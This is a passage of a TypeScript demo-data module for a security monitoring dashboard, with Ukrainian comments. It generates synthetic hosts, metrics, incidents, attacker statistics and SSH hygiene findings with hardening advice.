// Демо-режим: повністю локальний «двигун» з правдоподібними даними.
// Дозволяє оцінити продукт без серверів і робити скриншоти. IP — лише з документаційних
// діапазонів (RFC 5737), імена хостів вигадані.
import type {
  AuditEvent,
  Attestations,
  ConnectionsReport,
  Container,
  ControlResult,
  ExpectedImportResult,
  HygieneHistory,
  HostState,
  Incident,
  IpIntel,
  MetricSample,
  Monitor,
  MonitorCheck,
  MonitorEvent,
  PersistenceReport,
  ProcessReport,
  SecurityPosture,
  SshConfigView,
  SocConfig,
  ThreatReport,
  VulnReport,
  FimReport,
  HygieneView,
  HygieneFinding,
  HygieneHost,
  HygieneKey,
  HygieneSeverity,
  ExpectedKey,
} from "./types";

import { settingsStore } from "./settings";
import { demoExtRequest } from "./demoExt";

/** Демо-тексти: українською для uk, англійською для решти мов. */
const L = (uk: string, en: string) => (settingsStore.value.lang === "uk" ? uk : en);

/* ---------------- Детермінований генератор ---------------- */

let seed = 42;
const rnd = () => {
  seed = (seed * 16807) % 2147483647;
  return (seed - 1) / 2147483646;
};
const ri = (a: number, b: number) => Math.floor(a + rnd() * (b - a + 1));
const pick = <T,>(arr: readonly T[]): T => arr[Math.floor(rnd() * arr.length)];
const NOW = () => Date.now();
const H = 3600000;
const D = 24 * H;
const ip = (n: number) => `${["203.0.113", "198.51.100", "192.0.2"][n % 3]}.${(n * 37) % 250 + 3}`;

/* ---------------- Хости ---------------- */

type HostSeed = { id: string; name: string; host: string; base: [number, number, number]; cores: number; mem: number; kernel: string; containers: string[] };

const HOSTS: HostSeed[] = [
  { id: "h_web01", name: "web-prod-01", host: "10.20.0.11", base: [34, 58, 61], cores: 8, mem: 16384, kernel: "6.8.0-45-generic", containers: ["nginx", "api-gateway", "node-app", "redis-cache"] },
  { id: "h_web02", name: "web-prod-02", host: "10.20.0.12", base: [41, 63, 57], cores: 8, mem: 16384, kernel: "6.8.0-45-generic", containers: ["nginx", "node-app", "otel-collector"] },
  { id: "h_db01", name: "db-primary", host: "10.20.1.5", base: [52, 81, 72], cores: 16, mem: 65536, kernel: "6.1.0-25-amd64", containers: ["postgres-16", "pgbouncer", "pg-exporter"] },
  { id: "h_edge", name: "edge-gateway", host: "10.20.0.2", base: [18, 37, 33], cores: 4, mem: 8192, kernel: "6.8.0-45-generic", containers: ["traefik", "crowdsec"] },
  { id: "h_k8s1", name: "k8s-worker-a", host: "10.20.3.21", base: [67, 72, 48], cores: 32, mem: 131072, kernel: "6.5.0-41-generic", containers: ["kubelet", "containerd", "cilium-agent", "fluent-bit", "prom-node"] },
  { id: "h_mail", name: "mail-relay", host: "10.20.4.8", base: [9, 29, 88], cores: 2, mem: 4096, kernel: "5.15.0-122-generic", containers: [] },
];

const IMAGES: Record<string, string> = {
  nginx: "nginx:1.27-alpine",
  "api-gateway": "kong:3.7",
  "node-app": "registry.local/app:2.14.3",
  "redis-cache": "redis:7.4",
  "otel-collector": "otel/opentelemetry-collector:0.108.0",
  "postgres-16": "postgres:16.4",
  pgbouncer: "bitnami/pgbouncer:1.23",
  "pg-exporter": "prometheuscommunity/postgres-exporter:0.15",
  traefik: "traefik:v3.1",
  crowdsec: "crowdsecurity/crowdsec:v1.6",
  kubelet: "k8s/kubelet:1.30",
  containerd: "containerd:1.7",
  "cilium-agent": "cilium/cilium:1.16",
  "fluent-bit": "fluent/fluent-bit:3.1",
  "prom-node": "prom/node-exporter:1.8",
};

const wave = (t: number, period: number, amp: number) => Math.sin((t / period) * Math.PI * 2) * amp;

function metricsAt(h: HostSeed, t: number) {
  const k = HOSTS.indexOf(h) + 1;
  const cpu = Math.max(2, Math.min(99, h.base[0] + wave(t + k * 7e5, 45 * 60000, 14) + wave(t, 6 * 60000, 5) + (Math.sin(t / 9973 + k) * 3)));
  const mem = Math.max(5, Math.min(97, h.base[1] + wave(t + k * 3e5, 80 * 60000, 6) + Math.sin(t / 7919) * 1.5));
  const disk = Math.min(96, h.base[2] + (t % D) / D * 0.6);
  const rx = Math.max(0, (2.4e6 + wave(t + k * 1e6, 30 * 60000, 1.6e6) + Math.sin(t / 3331) * 3e5) * (k === 4 ? 3 : 1));
  const tx = Math.max(0, (1.1e6 + wave(t + k * 9e5, 30 * 60000, 7e5)) * (k === 4 ? 2.5 : 1));
  const conn = Math.round(120 + wave(t, 20 * 60000, 60) + k * 40);
  return { cpu, mem, disk, rx, tx, conn };
}

function container(name: string, hi: number, t: number): Container {
  const exited = name === "otel-collector" && hi === 1;
  return {
    id: (name + hi).padEnd(12, "0").slice(0, 12),
    name,
    image: IMAGES[name] ?? `${name}:latest`,
    state: exited ? "exited" : "running",
    status: exited ? "Exited (137) 2 hours ago" : `Up ${ri(2, 40)} days`,
    ports: name === "nginx" ? "0.0.0.0:443->443/tcp, 0.0.0.0:80->80/tcp" : name === "postgres-16" ? "5432/tcp" : "",
    cpuPct: exited ? 0 : Math.max(0.1, 4 + Math.abs(Math.sin(t / 5000 + name.length)) * 22),
    memUsedMb: exited ? 0 : 80 + name.length * 41,
    memLimitMb: 2048,
  };
}

export function demoHosts(): HostState[] {
  const t = NOW();
  return HOSTS.map((h, i) => {
    const m = metricsAt(h, t);
    const offline = h.id === "h_mail" && Math.floor(t / 60000) % 9 === 0; // зрідка «блимає»
    return {
      id: h.id,
      name: h.name,
      host: h.host,
      port: 22,
      user: "soc",
      authType: "key",
      keyPath: "~/.ssh/id_ed25519",
      interval: 5,
      hasPassword: false,
      hostKey: `SHA256:${btoa(h.id + h.host).replace(/=+$/, "").padEnd(43, "Q").slice(0, 43)}`,
      tags: i < 2 ? ["prod", "web"] : i === 2 ? ["prod", "db"] : i === 3 ? ["edge"] : i === 4 ? ["k8s"] : ["mail"],
      jumpHostId: i === 2 ? "h_edge" : "",
      proxy: { type: "none", host: "", port: 0, user: "", hasPass: false },
      status: offline ? "connecting" : "online",
      error: "",
      metrics: {
        cpu: Math.round(m.cpu * 10) / 10,
        memTotalMb: h.mem,
        memUsedMb: Math.round((h.mem * m.mem) / 100),
        memPct: Math.round(m.mem),
        diskTotalKb: 512 * 1024 * 1024,
        diskUsedKb: Math.round(512 * 1024 * 1024 * (m.disk / 100)),
        diskPct: Math.round(m.disk),
        uptimeSec: 86400 * (12 + i * 9) + (t / 1000) % 86400,
        load1: Math.round(((m.cpu / 100) * h.cores) * 100) / 100,
        kernel: h.kernel,
        cores: h.cores,
        hostname: h.name,
        netRxBps: m.rx,
        netTxBps: m.tx,
        netRxTotal: 8e11 + i * 1e11,
        netTxTotal: 3e11 + i * 5e10,
        connections: m.conn,
      },
      containers: h.containers.map((c) => container(c, i, t)),
      networks: h.containers.length ? [{ id: "a1b2c3", name: "bridge", driver: "bridge", scope: "local" }, { id: "d4e5f6", name: `${h.name}-net`, driver: "bridge", scope: "local" }] : [],
      volumes: h.containers.length ? [{ name: `${h.name}-data`, driver: "local", scope: "local", mountpoint: `/var/lib/docker/volumes/${h.name}-data/_data` }] : [],
      dockerVersion: h.containers.length ? "27.2.0" : "-",
      updatedAt: t,
    };
  });
}

function history(id: string): MetricSample[] {
  const h = HOSTS.find((x) => x.id === id) ?? HOSTS[0];
  const t = NOW();
  return Array.from({ length: 180 }, (_, i) => {
    const at = t - (179 - i) * 60000;
    const m = metricsAt(h, at);
    return { at, cpu: m.cpu, memPct: m.mem, diskPct: m.disk, rx: m.rx, tx: m.tx, conn: m.conn };
  });
}

/* ---------------- Інциденти й аудит ---------------- */

const INC_TPL: [string, string, Incident["severity"], string][] = [
  ["Брутфорс SSH на {h}", "SSH brute force on {h}", "high", "brute-force"],
  ["Сканування портів з зовнішньої адреси", "Port scan from external address", "low", "recon / scan"],
  ["Підозрілий cron-запис у /etc/cron.d", "Suspicious cron entry in /etc/cron.d", "high", "persistence"],
  ["Процес-майнер xmrig на {h}", "Crypto-miner xmrig running on {h}", "critical", "malware"],
  ["Відкритий Redis 6379 у публічну мережу", "Redis 6379 exposed to the internet", "critical", "exposure"],
  ["Вимкнено auditd на {h}", "auditd disabled on {h}", "medium", "misconfiguration"],
  ["Ескалація привілеїв через sudoers", "Privilege escalation via sudoers", "high", "privilege-escalation"],
  ["Змінено /etc/ssh/sshd_config (FIM)", "/etc/ssh/sshd_config modified (FIM)", "medium", "integrity"],
  ["Аномальний вихідний трафік на 198.51.100.77", "Anomalous outbound traffic to 198.51.100.77", "high", "exfiltration"],
  ["Недоступний сервіс api.example.org", "Service api.example.org unreachable", "medium", "downtime"],
  ["Повторні невдалі входи sudo", "Repeated failed sudo attempts", "low", "credential access"],
  ["Новий SUID-бінарник у /tmp", "New SUID binary in /tmp", "high", "privilege-escalation"],
  ["Фішинговий лист із вкладенням", "Phishing email with attachment", "medium", "phishing"],
  ["Бекон на нетиповий домен (C2)", "Beacon to unusual domain (C2)", "critical", "c2 beacon"],
];
const ASSIGNEES = ["o.kovalenko", "m.nowak", "d.shevchenko", "l1-queue", "a.lin"];

let incidentsLang = "";
let incidentsCache: Incident[] = [];
/** Інциденти генеруються під поточну мову (і зберігають зміни в межах мови). */
function getIncidents(): Incident[] {
  const lang = settingsStore.value.lang === "uk" ? "uk" : "en";
  if (lang !== incidentsLang) {
    incidentsLang = lang;
    incidentsCache = genIncidents();
  }
  return incidentsCache;
}
function setIncidents(list: Incident[]) {
  incidentsCache = list;
}

function genIncidents(): Incident[] {
  seed = 7;
  const out: Incident[] = [];
  for (let n = 0; n < 34; n++) {
    const [tUk, tEn, sev, cat] = pick(INC_TPL);
    const title = L(tUk, tEn);
    const h = pick(HOSTS);
    const created = NOW() - ri(1, 29 * 24) * H - ri(0, 59) * 60000;
    const age = NOW() - created;
    const status: Incident["status"] = age > 6 * D ? (rnd() > 0.15 ? "closed" : "mitigated") : pick(["open", "investigating", "mitigated", "closed", "open"] as const);
    const ack = created + ri(4, 90) * 60000;
    const closedAt = created + ri(2, 40) * H;
    out.push({
      id: `inc_${n.toString(36)}${ri(100, 999)}`,
      title: title.replace("{h}", h.name),
      severity: sev,
      status,
      hostId: h.id,
      assignee: pick(ASSIGNEES),
      detail: L("Автоматично скорельовано з подій хоста. Перевір таймлайн і застосуй рекомендований плейбук.", "Automatically correlated from host events. Review the timeline and apply the recommended playbook."),
      category: cat,
      createdAt: created,
      updatedAt: status === "closed" || status === "mitigated" ? Math.min(NOW(), closedAt) : ack,
      timeline: [
        { at: created, text: L("Інцидент створено правилом кореляції", "Incident created by correlation rule") },
        { at: ack, text: L("Взято в роботу аналітиком", "Picked up by an analyst") },
        ...(status === "closed" ? [{ at: Math.min(NOW(), closedAt), text: L("Закрито: загрозу усунено", "Closed: threat remediated") }] : []),
      ],
    });
  }
  return out.sort((a, b) => b.createdAt - a.createdAt);
}

const ACTIONS = ["host.connect", "scan.security", "scan.vulns", "incident.update", "incident.create", "compliance.run", "terminal.open", "monitor.check", "container.restart", "playbook.run", "fim.baseline", "ioc.lookup"];
const audit: AuditEvent[] = (() => {
  seed = 11;
  const out: AuditEvent[] = [];
  for (let n = 0; n < 420; n++) {
    const dayAgo = ri(0, 13);
    const hour = rnd() < 0.78 ? ri(8, 19) : ri(0, 23);
    const d = new Date(NOW() - dayAgo * D);
    d.setHours(hour, ri(0, 59), ri(0, 59), 0);
    if (d.getTime() > NOW()) continue;
    out.push({ at: d.getTime(), actor: pick(["analyst", "system", "o.kovalenko", "m.nowak"]), action: pick(ACTIONS), target: pick(HOSTS).name, meta: {} });
  }
  return out.sort((a, b) => b.at - a.at);
})();

/* ---------------- Загрози ---------------- */

const GEO = [
  { cc: "CN", country: "China", city: "Shanghai", isp: "Example Telecom", lat: 31.2, lon: 121.5 },
  { cc: "RU", country: "Russia", city: "Moscow", isp: "Example Hosting", lat: 55.8, lon: 37.6 },
  { cc: "US", country: "United States", city: "Ashburn", isp: "Example Cloud", lat: 39.0, lon: -77.5 },
  { cc: "BR", country: "Brazil", city: "São Paulo", isp: "Example Net", lat: -23.5, lon: -46.6 },
  { cc: "IN", country: "India", city: "Mumbai", isp: "Example Broadband", lat: 19.1, lon: 72.9 },
  { cc: "VN", country: "Vietnam", city: "Hanoi", isp: "Example VN", lat: 21.0, lon: 105.8 },
  { cc: "NL", country: "Netherlands", city: "Amsterdam", isp: "Example VPS", lat: 52.4, lon: 4.9 },
  { cc: "KR", country: "South Korea", city: "Seoul", isp: "Example KR", lat: 37.6, lon: 127.0 },
  { cc: "DE", country: "Germany", city: "Frankfurt", isp: "Example DC", lat: 50.1, lon: 8.7 },
  { cc: "ID", country: "Indonesia", city: "Jakarta", isp: "Example ID", lat: -6.2, lon: 106.8 },
  { cc: "IR", country: "Iran", city: "Tehran", isp: "Example IR", lat: 35.7, lon: 51.4 },
  { cc: "ZA", country: "South Africa", city: "Johannesburg", isp: "Example ZA", lat: -26.2, lon: 28.0 },
];

function threats(): ThreatReport {
  seed = 23;
  const attackers = Array.from({ length: 26 }, (_, n) => {
    const g = GEO[n % GEO.length];
    return { ip: ip(n), count: Math.round(2400 / (n + 1.4) + ri(4, 60)), geo: { country: g.country, countryCode: g.cc, city: g.city, isp: g.isp, lat: g.lat + (rnd() - 0.5) * 3, lon: g.lon + (rnd() - 0.5) * 3 } };
  }).sort((a, b) => b.count - a.count);
  const countries = new Map<string, { cc: string; country: string; count: number }>();
  for (const a of attackers) {
    const c = countries.get(a.geo.countryCode) ?? { cc: a.geo.countryCode, country: a.geo.country, count: 0 };
    c.count += a.count;
    countries.set(a.geo.countryCode, c);
  }
  return {
    attackers,
    users: [["root", 4120], ["admin", 1630], ["ubuntu", 980], ["test", 640], ["postgres", 512], ["oracle", 288], ["git", 214], ["deploy", 162]].map(([user, count]) => ({ user: String(user), count: Number(count) })),
    accepted: [{ ip: "10.20.9.4", count: 42 }, { ip: "10.20.9.7", count: 17 }],
    countries: [...countries.values()].sort((a, b) => b.count - a.count),
    total: attackers.reduce((s, a) => s + a.count, 0),
    uniqueIps: attackers.length,
    at: NOW(),
    suspects: [{ ip: attackers[3].ip, user: "deploy", method: "password", accepted_ms: NOW() - 3 * 3600_000, failures_before: 37 }],
    hourly: Array.from({ length: 48 }, (_, h) => Math.round(40 + 30 * Math.sin(h / 4) + ri(0, 25) + (h > 40 ? 60 : 0))),
    engine: "rust-wasm",
  };
}

/* ---------------- Імпорт з ~/.ssh/config (демо) ---------------- */
function sshConfigDemo(): SshConfigView {
  const base = { userSource: "config" as const, keySource: "config" as const, keyExists: true, proxyJump: "", jump: { state: "none" as const }, ready: true, reasons: [] as string[] };
  return {
    path: "~/.ssh/config",
    found: true,
    skipped: 2,
    includedFiles: 2,
    warnings: ["An Include points outside ~/.ssh and was not read."],
    entries: [
      { ...base, alias: "bastion", host: "bastion.example.org", user: "ops", port: 22, keyPath: "/home/analyst/.ssh/id_ed25519" },
      { ...base, alias: "web-prod-03", host: "10.20.0.13", user: "deploy", port: 22, keyPath: "/home/analyst/.ssh/id_ed25519" },
      { ...base, alias: "staging", host: "staging.example.org", user: "ubuntu", port: 2222, keyPath: "/home/analyst/.ssh/id_ed25519" },
      { ...base, alias: "db-replica", host: "10.20.1.6", user: "postgres", port: 22, keyPath: "/home/analyst/.ssh/id_ed25519", proxyJump: "bastion", jump: { state: "batch" as const, spec: "bastion", via: "bastion" } },
      { ...base, alias: "cache-01", host: "10.20.2.9", user: "deploy", port: 22, keyPath: "/home/analyst/.ssh/id_ed25519", proxyJump: "vpn-gw.example.net", jump: { state: "unresolved" as const, spec: "vpn-gw.example.net" } },
      { ...base, alias: "legacy-gw", host: "198.51.100.20", user: "root", port: 22, keyPath: "/home/analyst/.ssh/id_rsa", ready: false, reasons: ["ProxyCommand is not supported"] },
      { ...base, alias: "backup-nas", host: "nas.example.org", user: "backup", userSource: "local" as const, port: 22, keyPath: "", keySource: "none" as const, keyExists: false, ready: false, reasons: ["No key found: add IdentityFile or place a key in ~/.ssh"] },
    ],
  };
}

/* ---------------- SSH-гігієна (демо) ----------------
 * У робочому режимі аналіз виконує Rust-ядро (server/hygiene.js + core/lemonsees-core/src/ssh.rs).
 * Тут — спрощене відтворення тих самих правил на демо-даних, щоб сторінку можна було оглянути без сервера.
 * Відбитки — справжні (згенеровані ssh-keygen) ключі з тестів ядра. */
const FP = {
  alice: "SHA256:UO3e7fNaujDTrJHSSWU1MosxbDhkcfckgQiWWgGVt3o",
  old: "SHA256:DmgzUgWSjsaRd0Nx+a2g4rWp6vXhaw95UWcg6vvKCCY",
  bob: "SHA256:cwwaTyq1czQRTe317HCvY1aRlYzaOBEOSvhxtjh4VYI",
  ci: "SHA256:6djpTzVZncUDyvu3a7EZQfOPCaanDGlNGXrHEe13Kow",
};
let hygExpected: ExpectedKey[] = [
  { fingerprint: FP.alice, owner: "Alice", purpose: "admin", hosts: [] },
  { fingerprint: FP.ci, owner: "CI", purpose: "deploy", hosts: [] },
];
let hygStale = 180;
let hygScannedAt: number | null = null;

function hygKey(user: string, fp: string, type: string, bits: number, comment: string, daysAgo: number | null, uses: number): HygieneKey {
  return { user, path: `/home/${user}/.ssh/authorized_keys`, key_type: type, bits, fingerprint: fp, comment, from_restricted: false, forced_command: false, restricted: false, last_used_ms: daysAgo === null ? null : NOW() - daysAgo * 86_400_000, uses };
}
function hygHost(id: string, name: string, settings: Record<string, string>, keys: HygieneKey[], extra: Partial<HygieneHost> = {}): HygieneHost {
  return { id, name, error: null, sshd_source: "sshd -T", settings: { permitrootlogin: "no", passwordauthentication: "no", permitemptypasswords: "no", maxauthtries: "4", x11forwarding: "no", pubkeyauthentication: "yes", ...settings }, defaulted: [], keys, unreadable: [], skipped_lines: 0, coverage_days: 400, truncated: false, ...extra };
}
function hygieneHosts(): HygieneHost[] {
  return [
    hygHost("h_web01", "web-prod-01", {}, [hygKey("alice", FP.alice, "ssh-ed25519", 256, "alice@laptop", 1, 41), hygKey("deploy", FP.ci, "ecdsa-sha2-nistp256", 256, "carol@ci", 0, 612)]),
    hygHost("h_web02", "web-prod-02", { passwordauthentication: "yes" }, [hygKey("alice", FP.alice, "ssh-ed25519", 256, "alice@laptop", 3, 17), hygKey("deploy", FP.ci, "ecdsa-sha2-nistp256", 256, "carol@ci", 0, 598)]),
    hygHost("h_db01", "db-primary", { permitrootlogin: "yes", maxauthtries: "10" }, [hygKey("alice", FP.alice, "ssh-ed25519", 256, "alice@laptop", 2, 9), hygKey("backup", FP.old, "ssh-rsa", 1024, "old@weak", 260, 3)]),
    hygHost("h_edge", "edge-gateway", {}, [hygKey("alice", FP.alice, "ssh-ed25519", 256, "alice@laptop", 5, 22), hygKey("ops", FP.bob, "ssh-rsa", 2048, "bob@work", 12, 8)]),
    hygHost("h_k8s1", "k8s-worker-a", {}, [hygKey("deploy", FP.ci, "ecdsa-sha2-nistp256", 256, "carol@ci", 0, 1203), hygKey("ops", FP.ci, "ecdsa-sha2-nistp256", 256, "carol@ci", 0, 331)]),
    { ...hygHost("h_mail", "mail-relay", {}, []), error: "connection timed out", sshd_source: "unavailable", settings: {}, coverage_days: null },
  ];
}

const HYG_TEXT: Record<string, [HygieneSeverity, string, string]> = {
  ROOT_LOGIN: ["high", "Root login over SSH is allowed", "Set 'PermitRootLogin no' and reload sshd."],
  PASSWORD_AUTH: ["high", "Password authentication is enabled", "After confirming key login works, set 'PasswordAuthentication no'."],
  MAX_AUTH_TRIES: ["low", "MaxAuthTries is high", "Lower MaxAuthTries to 4 or less."],
  KEY_WEAK_RSA: ["high", "RSA key shorter than 2048 bits", "Replace it with an Ed25519 key and remove this one."],
  KEY_UNKNOWN: ["high", "Key is not in the expected-keys list", "Find out who owns the key; add it to the list or remove it."],
  KEY_SHARED_USERS: ["medium", "One key is authorised for several accounts", "Give each account its own key."],
  KEY_ON_MANY_HOSTS: ["info", "Same key on several hosts", "Normal for one admin key; review it if the key is a shared service key."],
  KEY_STALE: ["low", "Key not used recently", "Confirm the key is still needed; remove it otherwise."],
  HOST_UNSCANNED: ["info", "Host was not scanned", "Check the connection to the host and scan again."],
};

function hygieneView(): HygieneView {
  const hosts = hygieneHosts();
  const findings: HygieneFinding[] = [];
  const add = (code: string, h: HygieneHost | null, extra: Partial<HygieneFinding> = {}) => {
    const [severity, title, suggestion] = HYG_TEXT[code];
    findings.push({ code, severity, host_id: h?.id ?? null, host_name: h?.name ?? null, user: null, fingerprint: null, params: {}, title, detail: title, suggestion, ...extra });
  };
  const exp = new Map(hygExpected.map((e) => [e.fingerprint, e]));
  const byFp = new Map<string, { hosts: Set<string>; users: Set<string> }>();
  let keysTotal = 0;
  for (const h of hosts) {
    if (h.error) {
      add("HOST_UNSCANNED", h, { params: { reason: h.error } });
      continue;
    }
    if (h.settings.permitrootlogin === "yes") add("ROOT_LOGIN", h, { params: { value: "yes", source: "sshd -T" } });
    if (h.settings.passwordauthentication === "yes") add("PASSWORD_AUTH", h, { params: { value: "yes", source: "sshd -T" } });
    if (Number(h.settings.maxauthtries) > 6) add("MAX_AUTH_TRIES", h, { params: { value: h.settings.maxauthtries } });
    for (const k of h.keys) {
      keysTotal++;
      const e = byFp.get(k.fingerprint) ?? { hosts: new Set<string>(), users: new Set<string>() };
      e.hosts.add(h.name);
      e.users.add(k.user);
      byFp.set(k.fingerprint, e);
      const base = { user: k.user, fingerprint: k.fingerprint };
      if (k.key_type === "ssh-rsa" && (k.bits ?? 0) < 2048) add("KEY_WEAK_RSA", h, { ...base, params: { bits: String(k.bits) } });
      if (exp.size && !exp.has(k.fingerprint)) add("KEY_UNKNOWN", h, { ...base, params: { comment: k.comment } });
      const age = k.last_used_ms === null ? null : Math.floor((NOW() - k.last_used_ms) / 86_400_000);
      if (age !== null && age >= hygStale) add("KEY_STALE", h, { ...base, params: { days: String(age) } });
    }
  }
  const shared = [...byFp].filter(([, v]) => v.users.size > 1).map(([fingerprint, v]) => ({ fingerprint, hosts: [...v.hosts], users: [...v.users] }));
  const many = [...byFp].filter(([, v]) => v.hosts.size > 1).map(([fingerprint, v]) => ({ fingerprint, hosts: [...v.hosts], users: [...v.users] }));
  for (const x of shared) add("KEY_SHARED_USERS", null, { fingerprint: x.fingerprint, params: { users: x.users.join(", "), hosts: x.hosts.join(", ") } });
  for (const x of many) add("KEY_ON_MANY_HOSTS", null, { fingerprint: x.fingerprint, params: { count: String(x.hosts.length), hosts: x.hosts.join(", ") } });
  const rank = ["critical", "high", "medium", "low", "info"];
  findings.sort((a, b) => rank.indexOf(a.severity) - rank.indexOf(b.severity) || (a.host_name ?? "").localeCompare(b.host_name ?? ""));
  const by_severity: Partial<Record<HygieneSeverity, number>> = {};
  for (const f of findings) by_severity[f.severity] = (by_severity[f.severity] ?? 0) + 1;
  return {
    core: true,
    scanning: false,
    scannedAt: hygScannedAt,
    scanEveryHours: 24,
    staleDays: hygStale,
    expected: hygExpected,
    hosts,
    report:
      hygScannedAt === null
        ? null
        : { generated_ms: NOW(), hosts_total: hosts.length, hosts_scanned: hosts.filter((h) => !h.error).length, keys_total: keysTotal, unique_keys: byFp.size, expected_declared: exp.size > 0, stale_days: hygStale, by_severity, findings, on_many_hosts: many, shared_users: shared, truncated: false },
  };
}

/** Історія сканів (демо): два скани з типовими змінами, щоб показати, як виглядає порівняння. */
function hygieneHistory(): HygieneHistory {
  if (hygScannedAt === null) return { limit: 10, hosts: [] };
  const to = hygScannedAt;
  const from = to - 24 * 3600_000;
  const empty = { comparable: true, skipped: [] as string[], added: [], removed: [], settings: [] };
  const scans = (n: number) => Array.from({ length: n }, (_, i) => ({ at: to - i * 24 * 3600_000, keys: 2, sshd_source: "sshd -T", truncated: false }));
  return {
    limit: 10,
    hosts: [
      {
        id: "h_db01",
        name: "db-primary",
        scans: scans(3),
        diff: {
          from,
          to,
          ...empty,
          added: [{ user: "backup", fingerprint: FP.old, key_type: "ssh-rsa", bits: 1024, path: "/home/backup/.ssh/authorized_keys" }],
          settings: [{ key: "permitrootlogin", from: "no", to: "yes", direction: "worse" as const }],
        },
      },
      {
        id: "h_web02",
        name: "web-prod-02",
        scans: scans(2),
        diff: { from, to, ...empty, removed: [{ user: "ops", fingerprint: FP.bob, key_type: "ssh-rsa", bits: 2048, path: "/home/ops/.ssh/authorized_keys" }], settings: [{ key: "maxauthtries", from: "10", to: "4", direction: "better" as const }] },
      },
      { id: "h_web01", name: "web-prod-01", scans: scans(2), diff: { from, to, ...empty } },
    ],
  };
}

/** Імпорт очікуваних ключів (демо): розуміє лише рядки SHA256:…, приватний ключ відхиляє; ключі повного формату потребують справжнього двигуна. */
function hygieneImportDemo(b: { text?: string; mode?: "merge" | "replace"; apply?: boolean }): ExpectedImportResult {
  const mode: "merge" | "replace" = b.mode === "replace" ? "replace" : "merge";
  const lines = String(b.text ?? "").split(/\r?\n/);
  const base = { mode, applied: false, rejected: null as string | null, entries: 0, errors: [] as { line: number; code: string }[], errorCount: 0, skipped: 0, lines: lines.length };
  if (lines.some((l) => /PRIVATE KEY-----|^PuTTY-User-Key-File/i.test(l))) return { ...base, rejected: "private-key", error: "Файл відхилено" };
  const found: ExpectedKey[] = [];
  lines.forEach((raw, i) => {
    const l = raw.trim();
    if (!l || l.startsWith("#")) return void base.skipped++;
    const m = /^(SHA256:[A-Za-z0-9+/]{43})(?:\s+(.*))?$/.exec(l);
    if (!m) return void base.errors.push({ line: i + 1, code: "unrecognised" });
    if (found.some((f) => f.fingerprint === m[1])) return void base.errors.push({ line: i + 1, code: "duplicate" });
    found.push({ fingerprint: m[1], owner: (m[2] ?? "").slice(0, 80), purpose: "", hosts: [] });
  });
  const have = new Set(hygExpected.map((e) => e.fingerprint));
  const added = found.filter((f) => !have.has(f.fingerprint)).length;
  const res = { ...base, entries: found.length, errorCount: base.errors.length, added, kept: found.length - added, removed: mode === "replace" ? hygExpected.filter((e) => !found.some((f) => f.fingerprint === e.fingerprint)).length : 0, total: 0 };
  res.total = mode === "replace" ? found.length : hygExpected.length + added;
  if (!b.apply) return { ...res, preview: found.map((f) => ({ fingerprint: f.fingerprint, owner: f.owner, source: "fingerprint" as const })) };
  if (mode === "replace" && base.errors.length) return { ...res, error: "У файлі є помилки: виправ їх або використай режим merge" };
  hygExpected = mode === "replace" ? found.map((f) => hygExpected.find((e) => e.fingerprint === f.fingerprint) ?? f) : [...hygExpected, ...found.filter((f) => !have.has(f.fingerprint))];
  return { ...res, applied: true, view: hygieneView() };
}

function posture(id: string): SecurityPosture {
  const k = Math.max(0, HOSTS.findIndex((h) => h.id === id));
  const weak = k === 2 || k === 5;
  return {
    risk: weak ? 46 : 18 + k * 3,
    grade: weak ? "warning" : "info",
    findings: [
      { severity: weak ? "critical" : "warning", text: weak ? L("PasswordAuthentication увімкнено", "PasswordAuthentication is enabled") : "MaxAuthTries > 4" },
      { severity: "warning", text: L(`${3 + k} пакетів з security-оновленнями`, `${3 + k} packages with pending security updates`) },
      { severity: "info", text: L("fail2ban активний, 12 банів за добу", "fail2ban active, 12 bans in the last day") },
      ...(weak ? [{ severity: "critical" as const, text: L("Порт 6379 відкритий на 0.0.0.0", "Port 6379 listening on 0.0.0.0") }] : []),
    ],
    ports: [
      { proto: "tcp", port: 22, addr: "0.0.0.0", public: true },
      { proto: "tcp", port: 443, addr: "0.0.0.0", public: k < 2 || k === 3 },
      { proto: "tcp", port: 80, addr: "0.0.0.0", public: k < 2 },
      { proto: "tcp", port: 9100, addr: "127.0.0.1", public: false },
      ...(weak ? [{ proto: "tcp", port: 6379, addr: "0.0.0.0", public: true }] : []),
    ],
    publicPortCount: weak ? 3 : 2,
    sessions: [{ user: "soc", tty: "pts/0", from: "10.20.9.4" }],
    lastLogins: ["soc pts/0 10.20.9.4 Mon 09:12", "deploy pts/1 10.20.9.7 Sun 22:40"],
    failedLogins: weak ? 1840 : 120 + k * 40,
    firewall: { tool: "nftables", active: !weak },
    updates: 3 + k,
    suid: 18 + k,
    ssh: { rootLogin: weak ? "yes" : "prohibit-password", passwordAuth: weak ? "yes" : "no", emptyPasswords: "no", x11: "no", maxAuthTries: weak ? "6" : "3" },
    fail2ban: true,
    at: NOW(),
  };
}

function vulns(id: string): VulnReport {
  const k = Math.max(0, HOSTS.findIndex((h) => h.id === id));
  const cats = [
    ["patching", "Патчі", 4, 2 + (k % 2)],
    ["ssh", "SSH", 5, k === 2 || k === 5 ? 2 : 4],
    ["exposure", "Експозиція", 4, k === 2 ? 1 : 3],
    ["accounts", "Облікові записи", 4, 3],
    ["filesystem", "Файлова система", 3, 2],
    ["services", "Сервіси", 3, 3],
  ] as const;
  const findings = [
    { id: "sec-updates", title: L("Є непоставлені security-оновлення", "Pending security updates"), category: "patching", categoryLabel: "Патчі", severity: "high", status: "vuln", detail: L(`${4 + k} security-оновлень очікують (openssl, sudo, libc6)`, `${4 + k} security updates pending (openssl, sudo, libc6)`), remediation: "sudo apt update && sudo apt upgrade" },
    { id: "ssh-pass", title: L("Вхід по паролю SSH", "SSH password login"), category: "ssh", categoryLabel: "SSH", severity: "high", status: k === 2 || k === 5 ? "vuln" : "ok", detail: "PasswordAuthentication yes", remediation: L("PasswordAuthentication no у sshd_config", "Set PasswordAuthentication no in sshd_config") },
    { id: "redis-public", title: L("Redis слухає на 0.0.0.0", "Redis listening on 0.0.0.0"), category: "exposure", categoryLabel: "Експозиція", severity: "critical", status: k === 2 ? "vuln" : "ok", detail: L("6379/tcp без автентифікації", "6379/tcp without authentication"), remediation: L("bind 127.0.0.1 та requirepass", "bind 127.0.0.1 and set requirepass") },
    { id: "reboot", title: L("Потрібне перезавантаження", "Reboot required"), category: "patching", categoryLabel: "Патчі", severity: "medium", status: k % 2 ? "vuln" : "ok", detail: L("Оновлено ядро", "Kernel updated"), remediation: L("sudo reboot у вікно обслуговування", "sudo reboot during a maintenance window") },
